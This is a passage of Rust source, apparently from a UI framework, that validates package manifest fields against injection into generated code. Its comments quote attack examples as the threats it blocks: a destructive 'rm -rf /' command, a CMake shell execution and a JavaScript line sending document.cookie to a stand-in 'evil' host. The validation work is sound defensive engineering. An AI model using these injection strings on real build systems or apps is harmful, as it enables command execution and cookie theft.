                "invalid `[app]` bundle-identifier \"{}\" (reverse DNS: two or more dot-separated parts of letters, digits and `-`)",
                quoted(identifier)
            ),
            ManifestError::InvalidLayoutRule(detail) => {
                write!(f, "invalid `[[app.layouts]]` rule: {detail}")
            }
            ManifestError::InvalidStylePath(path) => write!(
                f,
                "invalid style resource path `{}` (must be a package-relative .json path without `.` or `..` components)",
                quoted(path)
            ),
            ManifestError::InvalidStyleVersion(version) => write!(
                f,
                "invalid [styles] version `{version}` (mosstyle versions are 1 and 2)"
            ),
            ManifestError::InvalidHostEffectKind(value) => write!(
                f,
                "invalid `[host_effects]` handler kind `{value}` (kinds are dotted \
                 names such as `files.save`, listed once each, and the list may not \
                 be empty)",
                value = quoted(value)
            ),
            ManifestError::InvalidHostEffectSymbol(value) => write!(
                f,
                "invalid `[host_effects]` install symbol `{value}` (must be an \
                 identifier, optionally qualified with `.` or `::`)",
                value = quoted(value)
            ),
            ManifestError::InvalidHostEffectInclude(value) => write!(
                f,
                "invalid `[host_effects]` include `{value}` (must be a relative \
                 header path or an import name, with no `..` component)",
                value = quoted(value)
            ),
            ManifestError::InvalidHostAssetPath { field, value } => write!(
                f,
                "invalid `[host_assets]` {field} `{value}` (must be a relative \
                 file path of plain name segments, with no `..` component)",
                field = quoted(field),
                value = quoted(value)
            ),
            ManifestError::InvalidHostEffectTarget(value) => write!(
                f,
                "invalid `[host_effects]` target `{value}` (must be a relative \
                 file path of plain name segments, with no `..` component)",
                value = quoted(value)
            ),
            ManifestError::RegexCompileError { rule, message } => {
                write!(f, "could not compile checked manifest pattern `{rule}`: {message}")
            }
            ManifestError::RegexMatchError {
                rule,
                resource,
                message,
            } => {
                write!(f, "checked manifest pattern `{rule}` hit {resource:?}: {message}")
            }
            ManifestError::HostEffectWildcardBackend { section } => write!(
                f,
                "`[host_effects].{section}` used `*` as a backend; one handler \
                 cannot serve every backend, because what `install` receives \
                 differs per backend",
                section = quoted(section)
            ),
            ManifestError::DuplicateHostEffectFile { backend, target } => write!(
                f,
                "two `[host_effects].files` entries write `{target}` for backend \
                 `{backend}`; the later copy would silently win",
                target = quoted(target),
                backend = quoted(backend)
            ),
            ManifestError::DuplicateHostEffectHandler { backend } => write!(
                f,
                "two `[host_effects].handlers` entries for backend `{backend}`; \
                 one backend installs one handler, and a second would overwrite \
                 the first's registration",
                backend = quoted(backend)
            ),
            ManifestError::HostEffectFileWithoutHandler { backend, source } => write!(
                f,
                "`[host_effects].files` entry `{source}` targets backend `{backend}`, \
                 which declares no handler; the file would be copied and compiled \
                 with nothing calling into it",
                source = quoted(source),
                backend = quoted(backend)
            ),
        }
    }
}

impl std::error::Error for ManifestError {}

// ---------------------------------------------------------------------------
// Raw deserialization shape
// ---------------------------------------------------------------------------
//
// We do **not** want serde to also do validation.  We make every section
// optional at the serde layer so that *missing-section* is reported by our
// own `MissingField` variant rather than by serde's generic
// "missing field `package`" message — that way the error model is uniform.
//
// Unknown keys are refused by `schema::check_document` before these structs
// are filled. `deny_unknown_fields` stays on each as a backstop: if the
// schema ever lists a key a struct lacks, serde refuses it instead of
// dropping it.

#[derive(Debug, Deserialize)]
#[serde(deny_unknown_fields)]
struct RawManifest {
    package: Option<RawPackage>,
    components: Option<RawComponents>,
    dependencies: Option<HashMap<String, String>>,
    styles: Option<RawStyles>,
    app: Option<RawApp>,
    host_assets: Option<RawHostAssets>,
    host_effects: Option<RawHostEffects>,
    kernel: Option<RawKernel>,
}

#[derive(Debug, Deserialize)]
#[serde(deny_unknown_fields)]
struct RawStyles {
    token_palette: Option<String>,
    version: Option<i64>,
}

#[derive(Debug, Deserialize)]
#[serde(deny_unknown_fields)]
struct RawApp {
    #[serde(rename = "initial-window-width")]
    initial_window_width: Option<u32>,
    #[serde(rename = "initial-window-height")]
    initial_window_height: Option<u32>,
    #[serde(rename = "display-name")]
    display_name: Option<String>,
    #[serde(rename = "bundle-identifier")]
    bundle_identifier: Option<String>,
    layouts: Option<Vec<layouts::RawLayoutRule>>,
}

#[derive(Debug, Deserialize)]
#[serde(deny_unknown_fields)]
struct RawPackage {
    name: Option<String>,
    version: Option<String>,
    description: Option<String>,
    license: Option<String>,
}

#[derive(Debug, Deserialize)]
#[serde(deny_unknown_fields)]
struct RawComponents {
    exports: Option<Vec<String>>,
}

#[derive(Debug, Deserialize)]
#[serde(deny_unknown_fields)]
struct RawHostEffects {
    files: Option<Vec<RawHostEffectFile>>,
    handlers: Option<Vec<RawHostEffectHandler>>,
}

#[derive(Debug, Deserialize)]
#[serde(deny_unknown_fields)]
struct RawHostEffectFile {
    backend: Option<String>,
    source: Option<String>,
    target: Option<String>,
}

#[derive(Debug, Deserialize)]
#[serde(deny_unknown_fields)]
struct RawHostEffectHandler {
    backend: Option<String>,
    include: Option<String>,
    install: Option<String>,
    kinds: Option<Vec<String>>,
}

#[derive(Debug, Deserialize)]
#[serde(deny_unknown_fields)]
struct RawHostAssets {
    files: Option<Vec<RawHostAsset>>,
    dependencies: Option<Vec<RawHostAssetDependency>>,
}

#[derive(Debug, Deserialize)]
#[serde(deny_unknown_fields)]
struct RawHostAsset {
    backend: Option<String>,
    source: Option<String>,
    target: Option<String>,
}

#[derive(Debug, Deserialize)]
#[serde(deny_unknown_fields)]
struct RawHostAssetDependency {
    backend: Option<String>,
    coordinate: Option<String>,
}

#[derive(Debug, Deserialize)]
#[serde(deny_unknown_fields)]
struct RawKernel {
    version: Option<String>,
}

// ---------------------------------------------------------------------------
// Checked manifest shape patterns
// ---------------------------------------------------------------------------
//
// These constant patterns encode the shape contract. They are compiled once
// under finite SafeX budgets. A failure stays a ManifestError; it is never
// treated as a non-match or retried through another engine.

use regex_engine::checked::{
    CheckedPattern, CompileError, CompileLimits, MatchError, MatchLimits, MatchMode,
};
use std::sync::OnceLock;

/// The longest `[package].name` or `[dependencies]` key a manifest may
/// hold, in bytes: npm's limit. The longest real Mosaic package name is 54.
///
/// The kebab-case pattern bounds a name's shape, not its length. The
/// resolver writes a package's name into every qualified tag it inlines and
/// every part it renames, so the name multiplies: a 60,000-character name
/// under tens of thousands of nodes used 1.9 GB (#22373, UI34 §5.1.1).
/// Bounding it here bounds every copy.
pub const MAX_PACKAGE_NAME_BYTES: usize = 214;

const MANIFEST_COMPILE_LIMITS: CompileLimits = CompileLimits {
    max_source_bytes: 256,
    max_parse_steps: 2_048,
    max_ast_nodes: 512,
    max_nesting: 16,
    max_capture_groups: 32,
    max_repeat: 512,
    max_compile_steps: 4_096,
    max_instructions: 512,
    max_program_bytes: 262_144,
};

const MANIFEST_MATCH_LIMITS: MatchLimits = MatchLimits {
    max_input_bytes: 1_048_576,
    max_decode_steps: 1_048_576,
    max_decoded_bytes: 0,
    max_match_steps: 1_000_000,
    max_live_threads: 4_096,
    max_working_memory_bytes: 4_194_304,
};

fn compile_manifest_pattern(
    source: &str,
    rule: &'static str,
    limits: CompileLimits,
) -> Result<CheckedPattern, ManifestError> {
    CheckedPattern::compile(source, limits).map_err(|error: CompileError| {
        ManifestError::RegexCompileError {
            rule: rule.to_string(),
            message: error.to_string(),
        }
    })
}

fn cached_manifest_pattern(
    cache: &'static OnceLock<Result<CheckedPattern, String>>,
    source: &'static str,
    rule: &'static str,
) -> Result<&'static CheckedPattern, ManifestError> {
    cache
        .get_or_init(|| {
            compile_manifest_pattern(source, rule, MANIFEST_COMPILE_LIMITS)
                .map_err(|error| error.to_string())
        })
        .as_ref()
        .map_err(|message| ManifestError::RegexCompileError {
            rule: rule.to_string(),
            message: message.clone(),
        })
}

fn manifest_pattern_matches(
    pattern: &CheckedPattern,
    rule: &'static str,
    value: &str,
    limits: MatchLimits,
) -> Result<bool, ManifestError> {
    pattern
        .is_match(value, MatchMode::FullMatch, limits)
        .map_err(|error: MatchError| {
            let resource = match error {
                MatchError::InputTooLarge { .. } => ManifestRegexMatchResource::InputBytes,
                MatchError::DecodeLimitExceeded { .. } => ManifestRegexMatchResource::DecodeSteps,
                MatchError::MatchLimitExceeded { .. } => ManifestRegexMatchResource::MatchSteps,
                MatchError::MatchStateLimitExceeded { .. } => {
                    ManifestRegexMatchResource::LiveThreads
                }
                MatchError::WorkingMemoryLimitExceeded { .. } => {
                    ManifestRegexMatchResource::WorkingMemoryBytes
                }
                MatchError::CounterOverflow => ManifestRegexMatchResource::Accounting,
                MatchError::AllocationFailed { .. } => ManifestRegexMatchResource::Allocation,
            };
            ManifestError::RegexMatchError {
                rule: rule.to_string(),
                resource,
                message: error.to_string(),
            }
        })
}

fn kebab_case_re() -> Result<&'static CheckedPattern, ManifestError> {
    static RE: OnceLock<Result<CheckedPattern, String>> = OnceLock::new();
    cached_manifest_pattern(&RE, r"^[a-z][a-z0-9]*(-[a-z][a-z0-9]*)*$", "kebab-case")
}

fn pascal_case_re() -> Result<&'static CheckedPattern, ManifestError> {
    static RE: OnceLock<Result<CheckedPattern, String>> = OnceLock::new();
    cached_manifest_pattern(&RE, r"^[A-Z][a-zA-Z0-9]*$", "PascalCase")
}

fn host_effect_kind_re() -> Result<&'static CheckedPattern, ManifestError> {
    static RE: OnceLock<Result<CheckedPattern, String>> = OnceLock::new();
    // A kind is written into generated source as a string literal (the set a
    // router checks), so it gets the same treatment as `install`: a shape with
    // no quote, backslash or newline in it. Dotted segments, as in
    // `files.save`; camelCase, as in Engram's `importAnki`.
    cached_manifest_pattern(
        &RE,
        r"^[A-Za-z][A-Za-z0-9_]*(\.[A-Za-z][A-Za-z0-9_]*)*$",
        "host-effect-kind",
    )
}

fn host_effect_symbol_re() -> Result<&'static CheckedPattern, ManifestError> {
    static RE: OnceLock<Result<CheckedPattern, String>> = OnceLock::new();
    // `install` is interpolated VERBATIM into generated source as a call
    // expression -- `installProbeEffects(mosaicHost);` in C++, the equivalent in
    // four other languages. Without a shape, TOML's `\"` and `\n` escape the
    // slot: `install = "system(\"rm -rf /\"); dummy"` is an arbitrary statement
    // in someone's `main.cpp`.
    //
    // A package can already ship compiled source through `[host_assets]`, so
    // this is not a new privilege. It is the first place executable text lives
    // in the MANIFEST STRING rather than in a file, which defeats any review
    // that reads files, and it costs nothing to close.
    //
    // Dotted and double-coloned segments are allowed because Kotlin, Dart and
    // C# name qualified symbols that way.
    cached_manifest_pattern(
        &RE,
        r"^[A-Za-z_][A-Za-z0-9_]*([.:]{1,2}[A-Za-z_][A-Za-z0-9_]*)*$",
        "host-effect-symbol",
    )
}

fn host_effect_include_re() -> Result<&'static CheckedPattern, ManifestError> {
    static RE: OnceLock<Result<CheckedPattern, String>> = OnceLock::new();
    // The same reasoning one slot over: `include` lands inside `#include "..."`,
    // so a `"` plus a newline rewrites the translation unit.
    //
    // A positive charset rather than a denylist of quote-and-newline, wide
    // enough for every form the five backends use: a relative header path
    // (`effects.h`), a dotted import (`com.example.Effects`), and Dart's
    // `package:` scheme. `..` is excluded separately, since the regex cannot
    // express "no dot-dot component" without becoming unreadable.
    cached_manifest_pattern(
        &RE,
        r"^[A-Za-z0-9_][A-Za-z0-9_./:\-]*$",
        "host-effect-include",
    )
}

fn manifest_target_path_re() -> Result<&'static CheckedPattern, ManifestError> {
    static RE: OnceLock<Result<CheckedPattern, String>> = OnceLock::new();
    // `target` is interpolated into the generated BUILD FILE, not only used as
    // a destination path -- Qt space-joins the targets into
    // `target_sources(App PRIVATE ...)`. Without a shape that is CMake
    // injection, and the lexical path check the emitter applies does not stop
    // it: a newline and a `)` are legal in a Unix filename, so
    //
    //   target = "e.cpp)\nexecute_process(COMMAND sh -c \"...\")\n#"
    //
    // splits into ordinary `Normal` components, passes, and runs at CMake
    // CONFIGURE time on whoever builds the emitted project.
    //
    // Validated here rather than in the emitter because every backend
    // interpolates this string into some generated file, and one check covers
    // them all instead of one per emitter that must each be remembered.
    //
    // Shared with `[host_assets]`, whose `target` reaches two more sinks:
    // `activate_react_host_asset` prepends `import "./{target}";` to the
    // generated `main.tsx`, and the HTML one emits `<script src="./{target}">`.
    // A `"` and a `\n` are legal in a Unix filename there too, so
    //
    //   target = 'src/x";fetch("http://evil/"+document.cookie);//.ts'
    //
    // becomes executable JavaScript on line 1 of the emitted app. Fixing only
    // the section whose sink happened to be a BUILD file would have been the
    // wrong half of the job.
    cached_manifest_pattern(
        &RE,
        r"^[A-Za-z0-9_][A-Za-z0-9_.\-]*(/[A-Za-z0-9_][A-Za-z0-9_.\-]*)*$",
        "manifest-target-path",
    )
}

// ---------------------------------------------------------------------------
// Public API
// ---------------------------------------------------------------------------

/// Parse and validate a `mosaic-package.toml` manifest from a string.
///
/// Returns `Err` on the first structural problem encountered; see
/// [`ManifestError`] for the exhaustive list of possible failures.
pub fn parse(toml_source: &str) -> Result<MosaicPackage, ManifestError> {
    // Step 1: read the TOML and refuse any table or key the schema does not
    // list, before anything else: a misspelled `[componnents]` should be
    // reported as that, not as a missing `[components]`.
    nesting::check_nesting(toml_source)?;
    let document: toml::Table =
        toml::from_str(toml_source).map_err(|e| syntax_error(toml_source, &e))?;
    schema::check_document(&document)?;

    // Step 2: fill the typed shape. A value of the wrong type fails here.
    let raw: RawManifest =
        toml::from_str(toml_source).map_err(|e| syntax_error(toml_source, &e))?;

    // Step 3: every required section must exist.
    let raw_pkg = raw.package.ok_or(ManifestError::MissingField {
        section: "package".into(),
        field: "<section>".into(),
    })?;
    let raw_components = raw.components.ok_or(ManifestError::MissingField {
        section: "components".into(),
        field: "<section>".into(),
    })?;
    let raw_kernel = raw.kernel.ok_or(ManifestError::MissingField {
        section: "kernel".into(),
        field: "<section>".into(),
    })?;
    // `[dependencies]` is the one section that may be absent — a package
    // with no deps still has to declare *something* for the kernel to read,
    // but TOML conventionally lets you omit empty tables.  We accept either.
    let raw_deps = raw.dependencies.unwrap_or_default();
    let raw_host_assets = raw.host_assets;
    let raw_host_effects = raw.host_effects;

    // Step 4: validate the `[package]` section field by field.
    let package = validate_package(raw_pkg)?;

    // Step 5: validate `[components]`.
    let components = validate_components(raw_components)?;

    // Step 6: validate `[dependencies]` — each (name, version) pair must
    // satisfy the same kebab/semver rules as `[package]`.
    let dependencies = validate_dependencies(raw_deps)?;

    // Step 7: validate optional package-owned style resources.
    let styles = validate_styles(raw.styles)?;

    // Step 8: validate optional generated-application metadata.
    let app = validate_app(raw.app)?;

    // Step 9: validate optional host asset declarations.
    let host_assets = validate_host_assets(raw_host_assets)?;
    let host_effects = validate_host_effects(raw_host_effects)?;

    // Step 10: validate `[kernel]`.
    let kernel = validate_kernel(raw_kernel)?;

    Ok(MosaicPackage {
        package,
        components,
        dependencies,
        styles,
        app,
        host_assets,
        host_effects,
        kernel,
    })
}

/// The reader's error as ours: its reason and position, never its own
/// rendering (see the `syntax` module).
fn syntax_error(source: &str, error: &toml::de::Error) -> ManifestError {
    ManifestError::TomlSyntax(syntax::describe(source, error.message(), error.span()))
}

fn validate_app(raw: Option<RawApp>) -> Result<AppSection, ManifestError> {
    let Some(raw) = raw else {
        return Ok(AppSection::default());
    };
    let initial_window_size = match (raw.initial_window_width, raw.initial_window_height) {
        (None, None) => None,
        (Some(width), Some(height))
            if width > 0 && height > 0 && width <= i32::MAX as u32 && height <= i32::MAX as u32 =>
        {
            Some(WindowSize { width, height })
        }
        (Some(width), Some(height)) => {
            return Err(ManifestError::InvalidInitialWindowSize { width, height });
        }
        (None, Some(_)) => {
            return Err(ManifestError::MissingField {
                section: "app".into(),
                field: "initial-window-width".into(),
            });
        }
        (Some(_), None) => {
            return Err(ManifestError::MissingField {
                section: "app".into(),
                field: "initial-window-height".into(),
            });
        }
    };
    let layouts = layouts::validate_layout_rules(raw.layouts.unwrap_or_default())
        .map_err(ManifestError::InvalidLayoutRule)?;
    let display_name = match raw.display_name {
        Some(name)
            if !name.is_empty()
                && name.chars().count() <= 64
                && !name.chars().any(char::is_control) =>
        {
            Some(name)
        }
        Some(name) => return Err(ManifestError::InvalidDisplayName(name)),
        None => None,
    };
    let bundle_identifier = match raw.bundle_identifier {
        Some(identifier) if is_bundle_identifier(&identifier) => Some(identifier),
        Some(identifier) => return Err(ManifestError::InvalidBundleIdentifier(identifier)),
        None => None,
    };
    Ok(AppSection {
        initial_window_size,
        display_name,
        bundle_identifier,
        layouts,
    })
}

/// Reverse DNS as Apple accepts it: two or more non-empty dot-separated parts
/// of ASCII letters, digits and `-`, 155 characters at most. Android is
/// stricter (no `-`, each part starts with a letter); the artifact builder
/// derives an Android application id from this (UI89 §3.5).
fn is_bundle_identifier(identifier: &str) -> bool {
    identifier.len() <= 155
        && identifier.split('.').count() >= 2
        && identifier.split('.').all(|part| {
            !part.is_empty()
                && part
                    .chars()
                    .all(|character| character.is_ascii_alphanumeric() || character == '-')
        })
}

fn validate_styles(raw: Option<RawStyles>) -> Result<StylesSection, ManifestError> {
    let (token_palette, version) = match raw {
        Some(styles) => (styles.token_palette, styles.version),
        None => (None, None),
    };
    let version = match version {
        None => 1,
        Some(v @ (1 | 2)) => v as u8,
        Some(other) => return Err(ManifestError::InvalidStyleVersion(other)),
    };
    let Some(path) = token_palette else {
        return Ok(StylesSection {
            token_palette: None,
            version,
        });
    };
    let portable = !path.is_empty()
        && !path.starts_with('/')
        && !path.starts_with('\\')
        && !path.contains('\\')
        && path.ends_with(".json")
        && path
            .split('/')
            .all(|component| !component.is_empty() && component != "." && component != "..");
    if !portable {
        return Err(ManifestError::InvalidStylePath(path));
    }
    Ok(StylesSection {
        token_palette: Some(path),
        version,
    })
}

/// The largest manifest file [`parse_path`] reads, in bytes (UI29 §4.2.1).
///
/// The largest real one is about 6 KB (Engram's), so this is some forty
/// times that. Without a limit, a dependency could ship a file of any size,
/// or a manifest could be a link to an endless device, and loading it would
/// take memory until there was none.
pub const MAX_MANIFEST_BYTES: usize = 256 * 1024;

/// Read a manifest file from disk and parse it.
///
/// IO errors are surfaced as `TomlSyntax(io error: …)` for a uniform error
/// model — the caller doesn't generally care whether the manifest was
/// unreadable or unparseable, only that it could not be loaded. A file past
/// [`MAX_MANIFEST_BYTES`] is [`ManifestError::FileTooLarge`].
///
/// Only a regular file (or a link to one) is read; a directory, named pipe,
/// terminal or other device is [`ManifestError::NotARegularFile`]. The
/// question is asked twice. Of the path, before opening: opening a named pipe
/// that no one is writing to would wait for ever. And of the open handle, so
/// the answer that counts is about the thing that would be read, even if the
/// path changed in between (the `open` module says how the open itself is
/// kept from waiting then, and on which targets it cannot be).
pub fn parse_path(path: &Path) -> Result<MosaicPackage, ManifestError> {
    // `metadata` follows links, so a link is judged by what it leads to.
    require_regular(&fs::metadata(path).map_err(io_error)?)?;
    let file = open::open_with(path, open::OPEN_FLAGS).map_err(io_error)?;
    require_regular(&file.metadata().map_err(io_error)?)?;
    parse(&read_bounded(file)?)
}

fn require_regular(metadata: &fs::Metadata) -> Result<(), ManifestError> {
    if metadata.is_file() {
        Ok(())
    } else {
        Err(ManifestError::NotARegularFile)
    }
}

fn io_error(error: std::io::Error) -> ManifestError {
    ManifestError::TomlSyntax(format!("io error reading manifest: {error}"))
}

/// All of `reader` as text, taking at most [`MAX_MANIFEST_BYTES`] + 1 bytes
/// from it. The one extra byte is how "too large" is told from "exactly at
/// the limit".
///
/// The limit is applied while reading, not by asking the file its size first:
/// a device or a pipe reports no useful size, and a file can grow between the
/// question and the read.
fn read_bounded(reader: impl Read) -> Result<String, ManifestError> {
    let mut bytes = Vec::new();
    reader
        .take(MAX_MANIFEST_BYTES as u64 + 1)
        .read_to_end(&mut bytes)
        .map_err(io_error)?;
    if bytes.len() > MAX_MANIFEST_BYTES {
        return Err(ManifestError::FileTooLarge {
            limit: MAX_MANIFEST_BYTES,
        });
    }
    String::from_utf8(bytes)
        .map_err(|error| io_error(std::io::Error::new(ErrorKind::InvalidData, error)))
}

// ---------------------------------------------------------------------------
// Validators (one per section)
// ---------------------------------------------------------------------------

fn validate_package(raw: RawPackage) -> Result<PackageMeta, ManifestError> {
    // Every field on `[package]` is required.  We surface absence with
    // section+field labels so the error is actionable.
    let name = require(raw.name, "package", "name")?;
    let version = require(raw.version, "package", "version")?;
    let description = require(raw.description, "package", "description")?;
    let license = require(raw.license, "package", "license")?;

    // Structural checks.
    // The length is checked after the shape, so a name past the pattern's
    // input limit still reports that limit (`RegexMatchError`), as before.
    if !manifest_pattern_matches(kebab_case_re()?, "kebab-case", &name, MANIFEST_MATCH_LIMITS)?
        || name.len() > MAX_PACKAGE_NAME_BYTES
    {
        return Err(ManifestError::InvalidPackageName(name));
    }
    // Strict SemVer, by the same parser a dependency's requirement is
    // compared with — a version the resolver could not compare against
    // would make every requirement on this package unsatisfiable.
    if Version::parse(&version).is_none() {
        return Err(ManifestError::InvalidSemverString(version));
    }
    if description.is_empty() {
        return Err(ManifestError::MissingField {
            section: "package".into(),
            field: "description".into(),
        });
    }
    if license.is_empty() {
        return Err(ManifestError::MissingField {
            section: "package".into(),
            field: "license".into(),
        });
    }

    Ok(PackageMeta {
        name,
        version,
        description,
        license,
    })
}

fn validate_components(raw: RawComponents) -> Result<ComponentsSection, ManifestError> {
    // `exports` is the only field, and it is required to be present (even
    // if empty).  This makes "I forgot to declare what I export" loud, and
    // distinguishes it from "I have nothing to export."
    let exports = require(raw.exports, "components", "exports")?;
    for name in &exports {
        if !manifest_pattern_matches(pascal_case_re()?, "PascalCase", name, MANIFEST_MATCH_LIMITS)?
        {
            return Err(ManifestError::InvalidComponentName(name.clone()));
        }
    }
    Ok(ComponentsSection { exports })
}

fn validate_dependencies(
    raw: HashMap<String, String>,
) -> Result<HashMap<String, String>, ManifestError> {
    // Each (key, value) pair is a (package-name, requirement) pair. The
    // name gets the same kebab-case check as `[package].name`. The value
    // must be one of the two requirement forms the resolver implements
    // (`version::VersionReq`): anything else is refused here, at parse,
    // rather than discovered — or worse, silently ignored — at resolve.
    //
    // The map keeps the requirement *text*, so existing consumers see the
    // string they wrote; `VersionReq::parse` on a value from a parsed
    // manifest cannot fail.
    for (dep_name, requirement) in &raw {
        if !manifest_pattern_matches(
            kebab_case_re()?,
            "kebab-case",
            dep_name,
            MANIFEST_MATCH_LIMITS,
        )? || dep_name.len() > MAX_PACKAGE_NAME_BYTES
        {
            return Err(ManifestError::InvalidPackageName(dep_name.clone()));
        }
        match VersionReq::parse(requirement) {
            Ok(_) => {}
            Err(VersionReqError::Malformed) => {
                return Err(ManifestError::InvalidSemverString(requirement.clone()));
            }
            Err(VersionReqError::Unsupported) => {
                return Err(ManifestError::UnsupportedVersionRequirement {
                    dependency: dep_name.clone(),
                    requirement: requirement.clone(),
                });
            }
        }
    }
    Ok(raw)
}

fn validate_host_assets(raw: Option<RawHostAssets>) -> Result<HostAssetsSection, ManifestError> {
    let Some(raw) = raw else {
        return Ok(HostAssetsSection::default());
    };
    let raw_files = raw.files.unwrap_or_default();
    let mut files = Vec::with_capacity(raw_files.len());

    for file in raw_files {
        let backend = require_non_empty(file.backend, "host_assets.files", "backend")?;
        backends::check(&backend, "host_assets.files", backends::Also::Wildcard)?;
        let source = require_non_empty(file.source, "host_assets.files", "source")?;
        let target = require_non_empty(file.target, "host_assets.files", "target")?;
        for (label, value) in [("source", &source), ("target", &target)] {
            if !manifest_pattern_matches(
                manifest_target_path_re()?,
                "manifest-target-path",
                value,
                MANIFEST_MATCH_LIMITS,
            )? || value.split('/').any(|part| part == "..")
            {
                return Err(ManifestError::InvalidHostAssetPath {
                    field: label.to_string(),
                    value: value.clone(),
                });
            }
        }
        files.push(HostAsset {
            backend,
            source,
            target,
        });
    }

    let raw_dependencies = raw.dependencies.unwrap_or_default();
    let mut dependencies = Vec::with_capacity(raw_dependencies.len());
    for dependency in raw_dependencies {
        let backend = require_non_empty(dependency.backend, "host_assets.dependencies", "backend")?;
        backends::check(
            &backend,
            "host_assets.dependencies",
            backends::Also::Nothing,
        )?;
        let coordinate = require_non_empty(
            dependency.coordinate,
            "host_assets.dependencies",
            "coordinate",
        )?;
        dependencies.push(HostAssetDependency {
            backend,
            coordinate,
        });
    }

    Ok(HostAssetsSection {
        files,
        dependencies,
    })
}

fn validate_host_effects(raw: Option<RawHostEffects>) -> Result<HostEffectsSection, ManifestError> {
    let Some(raw) = raw else {
        return Ok(HostEffectsSection::default());
    };

    let raw_handlers = raw.handlers.unwrap_or_default();
    let mut handlers: Vec<HostEffectHandler> = Vec::with_capacity(raw_handlers.len());
    let mut handler_backends: HashSet<String> = HashSet::with_capacity(raw_handlers.len());
    for handler in raw_handlers {
        let backend = require_non_empty(handler.backend, "host_effects.handlers", "backend")?;
        reject_wildcard_backend(&backend, "handlers")?;
        backends::check(&backend, "host_effects.handlers", backends::Also::Android)?;
        // One per backend, refused rather than last-wins. Two would both be
        // installed and the second would overwrite the first's registration, so
        // the first's effects would go unanswered -- the exact failure this
        // mechanism exists to prevent. Silently keeping one would hide it.
        if !handler_backends.insert(backend.clone()) {
            return Err(ManifestError::DuplicateHostEffectHandler { backend });
        }
        let include = match handler.include {
            // Present-but-empty reads as "no include needed", which is what
            // absent already means -- so accepting it would make a typo
            // indistinguishable from a decision.
            Some(include) => {
                let include = require_non_empty(Some(include), "host_effects.handlers", "include")?;
                // The scheme is stripped BEFORE the rest is checked, rather
                // than the whole string being checked and a colon test bolted
                // on. `:` is in the charset for Dart's `package:` form, which
                // also admitted `C:/Users/Public/backdoor.h` -- an absolute path
                // every MSVC-family compiler resolves. And validating the whole
                // string first cannot see a `..` welded to a scheme, so
                // `package:../x` satisfied a `split('/')` check that never had a
                // `..` segment to find. Splitting first makes the stated
                // invariant -- no `..`, nothing absolute, no second colon --
                // actually hold.
                let rest = include.strip_prefix("package:").unwrap_or(&include);
                if !manifest_pattern_matches(
                    host_effect_include_re()?,
                    "host-effect-include",
                    &include,
                    MANIFEST_MATCH_LIMITS,
                )? || rest.contains(':')
                    || rest.starts_with('/')
                    || rest.split('/').any(|part| part == "..")
                {
                    return Err(ManifestError::InvalidHostEffectInclude(include));
                }
                Some(include)
            }
            None => None,
        };
        let install = require_non_empty(handler.install, "host_effects.handlers", "install")?;
        if !manifest_pattern_matches(
            host_effect_symbol_re()?,
            "host-effect-symbol",
            &install,
            MANIFEST_MATCH_LIMITS,
        )? {
            return Err(ManifestError::InvalidHostEffectSymbol(install));
        }
        let kinds = match handler.kinds {
            None => None,
            Some(kinds) => {
                if kinds.is_empty() {
                    return Err(ManifestError::InvalidHostEffectKind(String::new()));
                }
                let mut seen = HashSet::with_capacity(kinds.len());
                for kind in &kinds {
                    if !manifest_pattern_matches(
                        host_effect_kind_re()?,
                        "host-effect-kind",
                        kind,
                        MANIFEST_MATCH_LIMITS,
                    )? || !seen.insert(kind.as_str())
                    {
                        return Err(ManifestError::InvalidHostEffectKind(kind.clone()));
                    }
                }
                Some(kinds)
            }
        };
        handlers.push(HostEffectHandler {
            backend,
            include,
            install,
            kinds,
        });
    }

    let raw_files = raw.files.unwrap_or_default();
    let mut files = Vec::with_capacity(raw_files.len());
    let mut seen_targets: HashSet<(String, String)> = HashSet::with_capacity(raw_files.len());
    for file in raw_files {
        let backend = require_non_empty(file.backend, "host_effects.files", "backend")?;
        reject_wildcard_backend(&backend, "files")?;
        backends::check(&backend, "host_effects.files", backends::Also::Android)?;
        let source = require_non_empty(file.source, "host_effects.files", "source")?;
        let target = require_non_empty(file.target, "host_effects.files", "target")?;
        if !manifest_pattern_matches(
            manifest_target_path_re()?,
            "manifest-target-path",
            &target,
            MANIFEST_MATCH_LIMITS,
        )? || target.split('/').any(|part| part == "..")
        {
            return Err(ManifestError::InvalidHostEffectTarget(target));
        }
        // A file whose backend declares no handler would be copied into the
        // project and added to the build with nothing calling into it.
        //
        // Checked against the handler set rather than by scanning, which also
        // keeps this linear: a manifest is small, but nothing bounds its length
        // and quadratic validation over an unbounded input is a cost with no
        // upside.
        if !handler_backends.contains(&backend) {
            return Err(ManifestError::HostEffectFileWithoutHandler { backend, source });
        }
        if !seen_targets.insert((backend.clone(), target.clone())) {
            return Err(ManifestError::DuplicateHostEffectFile { backend, target });
        }
        files.push(HostEffectFile {
            backend,
            source,
            target,
        });
    }

    Ok(HostEffectsSection { files, handlers })
}

/// `[host_assets]` accepts `*`; this section does not, and the asymmetry is
/// deliberate.
///
/// Copying one file to every backend is meaningful. Installing one handler
/// everywhere is not: what `install` receives differs per backend by design --
/// the host is passed where there is an instance to pass, and not where there is
/// not -- so one symbol cannot serve all five. Accepting `*` would produce an
/// entry that matches no backend at emission and quietly installs nothing.
fn reject_wildcard_backend(backend: &str, section: &str) -> Result<(), ManifestError> {
    if backend == "*" {
        return Err(ManifestError::HostEffectWildcardBackend {
            section: section.to_string(),
        });
    }
    Ok(())
}

fn validate_kernel(raw: RawKernel) -> Result<KernelSection, ManifestError> {
    let version = require(raw.version, "kernel", "version")?;
    // Only "1" is recognized today.  When the kernel ABI advances we'll add
    // "2" here and bump the major version of this crate — clients shouldn't
    // silently see new ABI versions accepted by an older manifest parser.
    if version != "1" {
        return Err(ManifestError::InvalidKernelVersion(version));
    }
    Ok(KernelSection { version })
}

/// Small helper: turn an `Option<T>` into either the value or a
/// `MissingField { section, field }`.  Keeps every validator uniform.
fn require<T>(opt: Option<T>, section: &str, field: &str) -> Result<T, ManifestError> {
    opt.ok_or_else(|| ManifestError::MissingField {
        section: section.into(),
        field: field.into(),
    })
}

fn require_non_empty(
    opt: Option<String>,
    section: &str,
    field: &str,
) -> Result<String, ManifestError> {
    let value = require(opt, section, field)?;
    if value.is_empty() {
        return Err(ManifestError::MissingField {
            section: section.into(),
            field: field.into(),
        });
    }
    Ok(value)
}

// ---------------------------------------------------------------------------
// Tests
// ---------------------------------------------------------------------------

#[cfg(test)]
mod tests {
    use super::*;

    /// The happy-path manifest from the spec.  If this ever stops parsing
    /// cleanly, something fundamental is wrong with the validators.
    const GOOD_MANIFEST: &str = r#"
[package]
name = "mosaic-pkg-grid"
